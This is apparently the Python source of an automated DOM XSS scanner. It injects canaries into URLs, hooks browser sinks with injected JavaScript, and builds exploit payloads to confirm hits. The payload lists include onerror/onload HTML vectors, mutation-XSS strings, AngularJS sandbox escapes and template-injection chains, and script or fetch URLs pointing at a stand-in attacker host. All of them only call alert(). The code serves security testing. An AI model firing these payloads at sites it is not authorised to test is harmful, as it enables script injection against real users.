from __future__ import annotations

import json
import re
import secrets
from urllib.parse import parse_qsl, quote, unquote, urlencode, urlsplit, urlunsplit

COMMON_NAMES = ("q", "s", "search", "query", "keyword", "term", "id", "name", "p", "page",
                "lang", "redirect", "url", "next", "return", "returnurl", "returnto",
                "return_to", "redirect_uri", "goto", "dest", "target", "continue",
                "callback", "ref", "view", "msg", "message", "error", "text", "title",
                "html", "data", "r", "u", "link", "path", "file", "template", "tab")

STORE_KEYS = ("xpars", "q", "search", "s", "redirect", "ref", "lang", "id", "name", "msg",
              "data", "token", "next", "url", "returnurl", "callback", "hash", "value",
              "user", "username", "theme", "config", "settings", "state")

HTML_SINKS = ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write",
              "document.writeln", "createContextualFragment", "srcdoc",
              "parseFromString")
JS_SINKS = ("eval", "Function", "setTimeout", "setInterval", "setAttribute:on",
            "pageerror")
URL_SINKS = ("location", "href", "src", "action", "formaction", "window.open",
             "setAttribute:href", "setAttribute:src", "setAttribute:action",
             "setAttribute:formaction", "setAttribute:data")

PARAM_NAME_RES = (
    re.compile(r"""(?:searchParams|URLSearchParams\([^)]*\))\s*\.\s*(?:get|getAll|has)\(\s*["'`]([A-Za-z0-9_.\-\[\]]{1,40})["'`]"""),
    re.compile(r"""getParameter(?:ByName)?\(\s*["'`]([A-Za-z0-9_.\-\[\]]{1,40})["'`]"""),
    re.compile(r"""getQueryParam\w*\(\s*["'`]([A-Za-z0-9_.\-\[\]]{1,40})["'`]"""),
    re.compile(r"""[?&]([A-Za-z0-9_.\-]{1,40})=(?:["'`]|\s*\+)"""),
    re.compile(r"""\[(?:\?&|&\?|\\?\?&|&\\?\?)\]\(?([A-Za-z0-9_.\-]{1,40})="""),
    re.compile(r"""["'`][?&#]([A-Za-z0-9_.\-]{1,40})=["'`]"""),
    re.compile(r"""(?:split|indexOf|includes|startsWith)\(\s*["'`][?&#]?([A-Za-z0-9_.\-]{1,40})=["'`]"""),
    re.compile(r"""\$route\.query\.([A-Za-z0-9_]{1,40})"""),
    re.compile(r"""\bquery(?:Params)?\[\s*["'`]([A-Za-z0-9_.\-]{1,40})["'`]\s*\]"""),
)
INPUT_NAME_RE = re.compile(r"""<(?:input|textarea|select)\b[^>]*\bname\s*=\s*["']?([A-Za-z0-9_.\-\[\]]{1,40})""",
                           re.IGNORECASE)


def mine_param_names(text, limit=60):
    out = []
    seen = set()
    for rx in PARAM_NAME_RES + (INPUT_NAME_RE,):
        for m in rx.finditer(text or ""):
            n = m.group(1)
            if n and n not in seen:
                seen.add(n)
                out.append(n)
                if len(out) >= limit:
                    return out
    return out


HOOK_JS = r"""
(() => {
  if (window.__xtHooked) return;
  window.__xtHooked = true;
  window.__xt = window.__xt || [];
  const PFX = __PFX__;
  const has = (v) => {
    try { const s = (typeof v === 'string') ? v : String(v); return s.indexOf(PFX) >= 0 ? s : null; }
    catch (e) { return null; }
  };
  const rec = (sink, v) => {
    const s = has(v);
    if (s === null) return;
    try {
      const i = s.indexOf(PFX);
      const r = {sink: sink, val: s.slice(Math.max(0, i - 120), i + 160), pos: i,
                 lead: s.slice(0, i).trim().length, ph: window.__xdphase || 'auto'};
      window.__xt.push(r);
      try { console.debug('__xt:' + JSON.stringify(r)); } catch (e) {}
    } catch (e) {}
  };
  const wrapSetter = (proto, prop, name) => {
    try {
      const d = Object.getOwnPropertyDescriptor(proto, prop);
      if (!d || !d.set) return;
      Object.defineProperty(proto, prop, {
        configurable: true, enumerable: d.enumerable,
        get: d.get,
        set: function (v) { rec(name, v); return d.set.call(this, v); }
      });
    } catch (e) {}
  };
  const wrapMethod = (obj, prop, name, argi) => {
    try {
      const orig = obj[prop];
      if (typeof orig !== 'function') return;
      obj[prop] = function () {
        try { rec(name, arguments[argi]); } catch (e) {}
        return orig.apply(this, arguments);
      };
    } catch (e) {}
  };
  window.__xtn = window.__xtn || [];
  try {
    ['get', 'getAll', 'has'].forEach((m) => {
      const o = URLSearchParams.prototype[m];
      URLSearchParams.prototype[m] = function (n) {
        try {
          const k = String(n);
          if (window.__xtn.indexOf(k) < 0 && window.__xtn.length < 80) {
            window.__xtn.push(k);
            try { console.debug('__xtn:' + k); } catch (e) {}
          }
        } catch (e) {}
        return o.apply(this, arguments);
      };
    });
  } catch (e) {}
  wrapSetter(Element.prototype, 'innerHTML', 'innerHTML');
  wrapSetter(Element.prototype, 'outerHTML', 'outerHTML');
  try { wrapSetter(ShadowRoot.prototype, 'innerHTML', 'innerHTML'); } catch (e) {}
  wrapMethod(Element.prototype, 'insertAdjacentHTML', 'insertAdjacentHTML', 1);
  wrapMethod(Document.prototype, 'write', 'document.write', 0);
  wrapMethod(Document.prototype, 'writeln', 'document.writeln', 0);
  wrapMethod(Range.prototype, 'createContextualFragment', 'createContextualFragment', 0);
  wrapMethod(DOMParser.prototype, 'parseFromString', 'parseFromString', 0);
  wrapSetter(HTMLIFrameElement.prototype, 'srcdoc', 'srcdoc');
  wrapSetter(HTMLIFrameElement.prototype, 'src', 'src');
  try { wrapSetter(HTMLFrameElement.prototype, 'src', 'src'); } catch (e) {}
  try { wrapSetter(HTMLBaseElement.prototype, 'href', 'base.href'); } catch (e) {}
  try {
    const of = window.fetch;
    if (typeof of === 'function') window.fetch = function (i) {
      try { rec('fetch', (typeof i === 'string') ? i : (i && i.url)); } catch (e) {}
      return of.apply(this, arguments);
    };
  } catch (e) {}
  try {
    const xo = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function (m, u) {
      try { rec('xhr.open', u); } catch (e) {}
      return xo.apply(this, arguments);
    };
  } catch (e) {}
  wrapSetter(HTMLScriptElement.prototype, 'src', 'src');
  wrapSetter(HTMLScriptElement.prototype, 'text', 'eval');
  wrapSetter(HTMLScriptElement.prototype, 'textContent', 'eval');
  wrapSetter(HTMLAnchorElement.prototype, 'href', 'href');
  wrapSetter(HTMLAreaElement.prototype, 'href', 'href');
  wrapSetter(HTMLFormElement.prototype, 'action', 'action');
  wrapSetter(HTMLButtonElement.prototype, 'formAction', 'formaction');
  wrapSetter(HTMLInputElement.prototype, 'formAction', 'formaction');
  wrapSetter(HTMLObjectElement.prototype, 'data', 'src');
  wrapSetter(HTMLEmbedElement.prototype, 'src', 'src');
  try {
    const sa = Element.prototype.setAttribute;
    Element.prototype.setAttribute = function (n, v) {
      try {
        const ln = String(n || '').toLowerCase();
        if (ln.slice(0, 2) === 'on') rec('setAttribute:on', v);
        else if (['href', 'src', 'action', 'formaction', 'data', 'srcdoc', 'xlink:href'].indexOf(ln) >= 0)
          rec(ln === 'srcdoc' ? 'srcdoc' : 'setAttribute:' + (ln === 'xlink:href' ? 'href' : ln), v);
      } catch (e) {}
      return sa.apply(this, arguments);
    };
  } catch (e) {}
  try {
    const sn = Element.prototype.setAttributeNS;
    Element.prototype.setAttributeNS = function (ns, n, v) {
      try {
        const ln = String(n || '').toLowerCase().replace(/^xlink:/, '');
        if (ln.slice(0, 2) === 'on') rec('setAttribute:on', v);
        else if (['href', 'src', 'action', 'formaction', 'data'].indexOf(ln) >= 0)
          rec('setAttribute:' + ln, v);
      } catch (e) {}
      return sn.apply(this, arguments);
    };
  } catch (e) {}
  try {
    const OF = window.Function;
    const NF = function () {
      try { rec('Function', Array.prototype.join.call(arguments, ',')); } catch (e) {}
      return OF.apply(this, arguments);
    };
    NF.prototype = OF.prototype;
    window.Function = NF;
  } catch (e) {}
  window.__xtt = window.__xtt || 0;
  ['setTimeout', 'setInterval'].forEach((fn) => {
    try {
      const o = window[fn];
      window[fn] = function (h, d) {
        if (typeof h === 'string') rec(fn, h);
        try {
          const ms = Number(d) || 0;
          const now = performance.now();
          if (fn === 'setTimeout' && ms > 0 && ms <= 6000 && now < 2500)
            window.__xtt = Math.max(window.__xtt || 0, now + ms);
        } catch (e) {}
        return o.apply(this, arguments);
      };
    } catch (e) {}
  });
  try {
    const rd = Object.getOwnPropertyDescriptor(Document.prototype, 'referrer');
    if (rd && rd.get) Object.defineProperty(Document.prototype, 'referrer', {
      configurable: true, enumerable: rd.enumerable,
      get: function () { window.__xtref = 1; return rd.get.call(this); }
    });
  } catch (e) {}
  try {
    const oe = window.eval;
    window.eval = function (x) { rec('eval', x); return oe(x); };
  } catch (e) {}
  try {
    const oo = window.open;
    window.open = function (u) { rec('window.open', u); return null; };
  } catch (e) {}
})();
"""

FRAMEWORK_JS = r"""
() => {
  try {
    if (window.angular || window.Vue || window.__VUE__) return true;
    if (document.querySelector('[ng-app],[data-ng-app],.ng-scope,[ng-controller],[data-v-app],[v-cloak],[data-server-rendered]')) return true;
  } catch (e) {}
  return false;
}
"""


def new_prefix():
    return "xt" + secrets.token_hex(3)


def hook_script(prefix):
    return HOOK_JS.replace("__PFX__", json.dumps(prefix))


WHOLE_HEAD = 40


class Plan:

    def __init__(self, url, extra_names=None, max_query=1800, common=True, max_hash=900):
        self.url = url.split("#")[0]
        self.frag = url.split("#", 1)[1] if "#" in url else ""
        self.prefix = new_prefix()
        self.canaries = {}
        self.n = 0
        parts = urlsplit(self.url)
        self.parts = parts
        try:
            existing = [k for k, _ in parse_qsl(parts.query, keep_blank_values=True)]
        except Exception:
            existing = []
        names = []
        for k in existing + list(extra_names or []) + (list(COMMON_NAMES) if common else []):
            if k and k not in names:
                names.append(k)
        self.hash_names = []
        hl = 0
        for k in list(extra_names or []) + list(COMMON_NAMES):
            if not k or k in self.hash_names:
                continue
            hl += len(k) + 16
            if hl > max_hash:
                break
            self.hash_names.append(k)
        self.query_names = []
        length = 0
        for k in names:
            length += len(k) + 16
            if length > max_query:
                break
            self.query_names.append(k)
        self.frag_names = []
        if "?" in self.frag:
            try:
                self.frag_names = [k for k, _ in parse_qsl(self.frag.split("?", 1)[1],
                                                           keep_blank_values=True)]
            except Exception:
                self.frag_names = []

    def canary(self, kind, name):
        self.n += 1
        c = "%s%s%dz" % (self.prefix, kind, self.n)
        self.canaries[c] = (kind, name)
        return c

    def build(self, value_for=None):
        qv = []
        for k in self.query_names:
            qv.append((k, value_for("q", k) if value_for else self.canary("q", k)))
        query = urlencode(qv, quote_via=quote, safe="")
        if self.frag_names:
            route = self.frag.split("?", 1)[0]
            fv = [(k, value_for("f", k) if value_for else self.canary("f", k))
                  for k in self.frag_names]
            frag = route + "?" + urlencode(fv, quote_via=quote, safe="")
        elif self.frag.startswith("/") or self.frag.startswith("!/"):
            fv = [(k, value_for("f", k) if value_for else self.canary("f", k))
                  for k in self.hash_names[:12]]
            frag = self.frag + "?" + urlencode(fv, quote_via=quote, safe="")
        else:
            head = value_for("h", "#") if value_for else self.canary("h", "#")
            kv = [(k, value_for("k", k) if value_for else self.canary("k", k))
                  for k in self.hash_names]
            frag = head + "&" + "&".join("%s=%s" % (quote(k, safe=""), frag_quote(v))
                                         for k, v in kv)
        self.last_query = query
        self.last_frag = frag
        return urlunsplit((self.parts.scheme, self.parts.netloc, self.parts.path, query, frag))

    def whole(self, text):
        t = unquote(text or "")
        out = []
        q = unquote(getattr(self, "last_query", "") or "")
        f = unquote(getattr(self, "last_frag", "") or "")
        if len(q) >= 12 and q[:WHOLE_HEAD] in t and ("?" + q[:WHOLE_HEAD]) not in t:
            out.append(("s", "?"))
        if len(f) >= 12 and f[:WHOLE_HEAD] in t and ("#" + f[:WHOLE_HEAD]) not in t:
            out.append(("h", "#"))
        return out

    def which(self, text):
        t = text or ""
        return [src for c, src in self.canaries.items() if c in t]


def frag_quote(v):
    return quote(v, safe="/:()'!*,;=?@$~[]{}|^\\")


def path_url(url, payload):
    base, _, frag = url.partition("#")
    parts = urlsplit(base)
    path = parts.path or "/"
    enc = quote(payload, safe="'()=,;:!*@$&+")
    return urlunsplit((parts.scheme, parts.netloc, path + enc, parts.query, frag))


ORIGIN_HINT_RE = re.compile(
    r"""origin\s*[)\]]?\s*\.\s*(?:indexOf|includes|endsWith|startsWith|search|match)\(\s*"""
    r"""["'`/]\^?(?:https?:(?:\\?/){2})?([A-Za-z0-9][A-Za-z0-9.\-]{2,80})""")


def mine_origin_hints(text, limit=4):
    out = []
    for m in ORIGIN_HINT_RE.finditer(text or ""):
        h = m.group(1).strip(".").lower()
        if h and h not in out:
            out.append(h)
            if len(out) >= limit:
                break
    return out


def msg_origins(url, hints=None):
    host = (urlsplit(url).hostname or "target").lower()
    out = ["https://xpars-origin.invalid", "https://%s.xpars-origin.invalid" % host,
           "https://xpars%s" % host]
    for h in hints or []:
        for og in ("https://%s.xpars-origin.invalid" % h, "https://xpars%s" % h):
            if og not in out:
                out.append(og)
    return out[:9]


ATTACKER = "https://xpars-origin.invalid"
ATTACKER_HOST = "xpars-origin.invalid"
ATTACKER_JS_RE = re.compile(r"^https?://(?:[^/?#]*[.@])?xpars-origin\.invalid/"
                            r"([A-Za-z0-9]{6,40})(?:\.js|\.html|/[^?#]*)?(?:[?#]|$)")
SCRIPT_URL_SINKS = ("src", "setAttribute:src", "setAttribute:href")
FETCH_SINKS = ("fetch", "xhr.open")


def attacker_js(url, rtype="script"):
    m = ATTACKER_JS_RE.match(url or "")
    if not m:
        return None
    if rtype == "script":
        return "application/javascript", "alert(/%s/.source)" % m.group(1)
    if rtype in ("fetch", "xhr"):
        return "text/html", "<img src=x onerror=alert(/%s/.source)>" % m.group(1)
    return None


def sink_class(sink):
    if sink in HTML_SINKS:
        return "html"
    if sink in JS_SINKS:
        return "js"
    return "url"


def exploit_payloads(sink, snippet, canary, m):
    a = "alert(/%s/.source)" % m
    cls = sink_class(sink)
    if cls == "url":
        out = ["javascript:%s" % a, "javascript:%s//" % a,
               "data:text/javascript,%s" % a]
        h = ATTACKER_HOST
        if sink in FETCH_SINKS:
            return ["//%s/%s.html" % (h, m), "https://%s/%s.html" % (h, m),
                    "/%s/%s.html" % (h, m), ".%s/%s.html?" % (h, m), "@%s/%s.html?" % (h, m)]
        if sink == "base.href":
            return ["//%s/%s/" % (h, m), "https://%s/%s/" % (h, m)]
        if sink in SCRIPT_URL_SINKS:
            out += ["//%s/%s.js" % (ATTACKER_HOST, m), "/%s/%s.js" % (ATTACKER_HOST, m),
                    ".%s/%s.js?" % (ATTACKER_HOST, m), "@%s/%s.js?" % (ATTACKER_HOST, m),
                    "1&callback=%s&jsonp=%s&cb=%s#" % (a, a, a)]
        return out
    if cls == "js":
        out = [a, "';%s//" % a, '";%s//' % a, "'-%s-'" % a, '"-%s-"' % a, "-%s-" % a,
               "`-%s-`" % a]
        return out
    out = ["<img src=x onerror=%s>" % a, "<svg onload=%s>" % a,
           "<noscript><p title=\"</noscript><img src=x onerror=%s>\">" % a,
           "<svg></p><title><a id=\"</title><img src=x onerror=%s>\">" % a,
           "<form><math><mtext></form><img src=x onerror=%s>" % a]
    i = (snippet or "").find(canary)
    pre = snippet[:i] if i >= 0 else ""
    lt = pre.rfind("<")
    gt = pre.rfind(">")
    if lt > gt:
        seg = pre[lt:]
        if seg.count('"') % 2 == 1:
            out.insert(0, '"><img src=x onerror=%s>' % a)
        elif seg.count("'") % 2 == 1:
            out.insert(0, "'><img src=x onerror=%s>" % a)
        if re.search(r"(?:href|src|action|formaction)\s*=\s*[\"']?$", seg, re.IGNORECASE):
            out.insert(0, "javascript:%s" % a)
    low = pre.lower()
    for tag in ("textarea", "title", "noscript", "style", "xmp"):
        if low.rfind("<" + tag) > low.rfind("</" + tag):
            out.insert(0, "</%s><img src=x onerror=%s>" % (tag, a))
    return out


MSG_JS = (
    "(items)=>{for(const [s,o,og] of items){"
    "const d=(v)=>{try{window.dispatchEvent(new MessageEvent('message',"
    "{data:v,origin:og,source:window}));}catch(e){}};"
    "if(s!==null)d(s);if(o!==null){d({type:o,data:o,message:o,text:o,html:o,url:o,content:o});"
    "d(JSON.stringify({type:o,data:o,message:o,text:o,html:o,url:o,content:o}));}}}")


CSTI_PAYLOADS = (
    "{{constructor.constructor('alert(/%s/.source)')()}}",
    "{{$on.constructor('alert(/%s/.source)')()}}",
    "{{_c.constructor('alert(/%s/.source)')()}}",
    "{{_openBlock.constructor('alert(/%s/.source)')()}}",
    "{{$el.ownerDocument.defaultView.alert(/%s/.source)}}",
    "{{x={'y':''.constructor.prototype};x['y'].charAt=[].join;$eval('x=alert(/%s/.source)');}}",
)

NG_ESCAPES = (
    "constructor.constructor('alert(/%s/.source)')()",
    "a='constructor';b={};a.sub.call.call(b[a].getOwnPropertyDescriptor("
    "b[a].getPrototypeOf(a.sub),a).value,0,'alert(/%s/.source)')()",
    "(_=''.sub).call.call({}[$='constructor'].getOwnPropertyDescriptor("
    "_.__proto__,$).value,0,'alert(/%s/.source)')()",
    "'a'.constructor.prototype.charAt=''.valueOf;$eval(\"x='\\\"+(y='alert(/%s/\\\\u002esource)')"
    "+eval(y)+\\\"'\");",
    "'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(/%s/.source)//');",
    "'a'.constructor.prototype.charAt=[].join;$eval('x=alert(/%s/.source)');",
    "x={'y':''.constructor.prototype};x['y'].charAt=[].join;$eval('x=alert(/%s/.source)');",
    "c=''.sub.call;b=''.sub.bind;a=''.sub.apply;c.$apply=$apply;c.$eval=b;op=$root.$$phase;"
    "$root.$$phase=null;od=$root.$digest;$root.$digest=({}).toString;C=c.$apply(c);"
    "$root.$$phase=op;$root.$digest=od;B=C(b,c,b);$evalAsync(\"astNode=pop();"
    "astNode.type='UnaryExpression';astNode.operator='(window.X?void0:(window.X=true,"
    "alert(/%s/.source)))+';astNode.argument={type:'Identifier',name:'foo'};\");"
    "m1=B($$asyncQueue.pop().expression,null,$root);m2=B(C,null,m1);[].push.apply=m2;"
    "a=''.sub;$eval('a(b.c)');[].push.apply=a;",
)


def csti_payloads(m, bare=False, wrap=("{{", "}}")):
    if bare:
        return [e % m for e in NG_ESCAPES]
    out = [t % m for t in CSTI_PAYLOADS]
    if tuple(wrap) != ("{{", "}}"):
        out = [wrap[0] + t[2:-2] + wrap[1] for t in out]
    for e in NG_ESCAPES:
        p = wrap[0] + (e % m) + wrap[1]
        if p not in out:
            out.append(p)
    return out


def records(vals, console_lines):
    out = []
    seen = set()
    for v in list(vals or []):
        if isinstance(v, dict):
            out.append(v)
    for line in console_lines or []:
        if not line.startswith("__xt:"):
            continue
        try:
            out.append(json.loads(line[5:]))
        except Exception:
            continue
    uniq = []
    for r in out:
        k = (r.get("sink"), r.get("val"))
        if k in seen:
            continue
        seen.add(k)
        uniq.append(r)
    return uniq


def hits_from(plan, recs, nav_urls, errors, target):
    hits = []
    seen = set()
    for r in recs:
        sink = r.get("sink") or ""
        val = r.get("val") or ""
        cls = sink_class(sink)
        found = [(val.find(c), c, src) for c, src in plan.canaries.items() if c in val]
        if not found:
            continue
        found.sort()
        if cls == "url":
            for src in plan.whole(val):
                k = (sink, src)
                if k not in seen:
                    seen.add(k)
                    hits.append({"sink": sink, "source": src, "snippet": val,
                                 "canary": found[0][1], "phase": r.get("ph") or "auto",
                                 "whole": True})
            if r.get("lead", 1) != 0:
                continue
        groups = {}
        for pos, c, src in found:
            groups.setdefault(src[0], (pos, c, src))
        for pos, c, src in sorted(groups.values()):
            k = (sink, src)
            if k in seen:
                continue
            seen.add(k)
            hits.append({"sink": sink, "source": src, "snippet": val, "canary": c,
                         "phase": r.get("ph") or "auto"})
    tbase = target.split("#")[0]
    for u in nav_urls or []:
        ub = u.split("#")[0]
        if ub == tbase or u.startswith("about:"):
            continue
        sp = urlsplit(u)
        head = (sp.netloc or "") + (sp.path or "")
        whole = plan.whole(head)
        if sp.netloc and sp.netloc != urlsplit(tbase).netloc and plan.which(u):
            for kind, raw in (("h", getattr(plan, "last_frag", "")),
                              ("s", getattr(plan, "last_query", ""))):
                lead = unquote(raw or "").split("://", 1)[-1].lstrip("/")
                if lead.startswith(sp.netloc) and (kind, "#" if kind == "h" else "?") not in whole:
                    whole.append((kind, "#" if kind == "h" else "?"))
        for src in whole:
            k = ("location", src)
            if k not in seen:
                seen.add(k)
                hits.append({"sink": "location", "source": src, "snippet": u[:200],
                             "canary": "", "whole": True})
        for src in plan.which(head):
            k = ("location", src)
            if k in seen:
                continue
            seen.add(k)
            canary = next((c for c, s in plan.canaries.items() if s == src and c in u), "")
            hits.append({"sink": "location", "source": src, "snippet": u[:200],
                         "canary": canary})
    for e in errors or []:
        for src in plan.which(e):
            k = ("pageerror", src)
            if k in seen:
                continue
            seen.add(k)
            canary = next((c for c, s in plan.canaries.items() if s == src and c in e), "")
            hits.append({"sink": "pageerror", "source": src, "snippet": e[:200],
                         "canary": canary})
    return hits


def inject_url(url, source, payload):
    kind, name = source
    base, _, frag = url.partition("#")
    parts = urlsplit(base)
    if kind == "q":
        try:
            pairs = parse_qsl(parts.query, keep_blank_values=True)
        except Exception:
            pairs = []
        pairs = [(k, v) for k, v in pairs if k != name] + [(name, payload)]
        q = urlencode(pairs, quote_via=quote, safe="")
        return urlunsplit((parts.scheme, parts.netloc, parts.path, q, frag))
    if kind == "f":
        route, _, fq = frag.partition("?")
        try:
            pairs = parse_qsl(fq, keep_blank_values=True)
        except Exception:
            pairs = []
        pairs = [(k, v) for k, v in pairs if k != name] + [(name, payload)]
        return urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query,
                           route + "?" + urlencode(pairs, quote_via=quote, safe="")))
    if kind == "h":
        return urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query, payload))
    if kind == "s":
        return urlunsplit((parts.scheme, parts.netloc, parts.path,
                           quote(payload, safe="/:()'!*,;=?@$~[]{}|^\\&+."), frag))
    if kind == "k":
        return urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query,
                           "%s=%s" % (quote(name, safe=""), frag_quote(payload))))
    if kind == "p":
        return path_url(url, payload)
    return url
